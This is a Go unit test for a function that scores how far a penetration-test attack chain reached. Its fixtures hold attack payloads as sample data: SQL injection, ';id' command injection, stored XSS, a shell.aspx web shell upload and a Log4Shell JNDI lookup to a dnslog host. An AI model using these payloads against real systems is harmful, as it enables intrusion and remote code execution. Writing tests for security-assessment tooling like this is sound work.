package zhulong

import "testing"

// 2026-12-09 P1-4:台账 rung 由 attempts 事实回填,rung5 必须是"服务端执行"。
func TestComputeMaxReachable(t *testing.T) {
	// A. 空 attempts → -1
	if rung, note := ComputeMaxReachable(nil); rung != -1 || note == "" {
		t.Fatalf("A 期望 -1 + note,实际 %d %q", rung, note)
	}

	// B. 只有 rung1 exploited → 1
	got, _ := ComputeMaxReachable([]ChainAttempt{
		{Rung: 1, Verdict: AttemptVerdictExploited, Payload: "id=1' UNION SELECT ...", Summary: "读到手机号"},
	})
	if got != 1 {
		t.Fatalf("B 期望 1,实际 %d", got)
	}

	// C. rung5 + payload ';id' + exploited → 5
	got, _ = ComputeMaxReachable([]ChainAttempt{
		{Rung: 3, Verdict: AttemptVerdictExploited, Payload: "upload .txt"},
		{Rung: 5, Verdict: AttemptVerdictExploited, Payload: ";id", Summary: "命令回显 uid=33(www-data)"},
	})
	if got != 5 {
		t.Fatalf("C 期望 5,实际 %d", got)
	}

	// D. rung5 只有 XSS → 夹回 4 且 note 提到 XSS
	got, note := ComputeMaxReachable([]ChainAttempt{
		{Rung: 5, Verdict: AttemptVerdictExploited, Payload: "<script>alert(1)</script>", Summary: "存储型 XSS 内联渲染"},
	})
	if got != 4 {
		t.Fatalf("D 期望夹回 4,实际 %d", got)
	}
	if !containsAny(note, "XSS", "客户端") {
		t.Fatalf("D note 应说明 XSS,实际 %q", note)
	}

	// E. rung5 有 attempt 但无执行标记 → 夹回 4 且 note 提到缺证据
	got, note = ComputeMaxReachable([]ChainAttempt{
		{Rung: 5, Verdict: AttemptVerdictProgress, Payload: "POST /upload file=shell.aspx", Summary: "上传成功"},
	})
	if got != 4 {
		t.Fatalf("E 期望夹回 4,实际 %d", got)
	}
	if !containsAny(note, "缺执行类证据") {
		t.Fatalf("E note 应说明缺执行类证据,实际 %q", note)
	}

	// F. rung3/rung5 混杂(没有 rung4)→ 5(OOB 回连算执行证据)
	got, _ = ComputeMaxReachable([]ChainAttempt{
		{Rung: 3, Verdict: AttemptVerdictExploited, Payload: "write"},
		{Rung: 5, Verdict: AttemptVerdictExploited, Payload: "${jndi:ldap://x.dnslog.cn/a}", Summary: "dnslog 回连命中"},
	})
	if got != 5 {
		t.Fatalf("F 期望 5,实际 %d", got)
	}

	// G. blocked/rejected 不参与计阶
	got, _ = ComputeMaxReachable([]ChainAttempt{
		{Rung: 5, Verdict: AttemptVerdictBlocked, Payload: ";id"},
		{Rung: 4, Verdict: AttemptVerdictExploited, Payload: "upload"},
	})
	if got != 4 {
		t.Fatalf("G 期望 4(blocked 不计阶),实际 %d", got)
	}
}

func containsAny(s string, subs ...string) bool {
	for _, sub := range subs {
		if len(sub) > 0 && len(s) >= len(sub) {
			for i := 0; i+len(sub) <= len(s); i++ {
				if s[i:i+len(sub)] == sub {
					return true
				}
			}
		}
	}
	return false
}
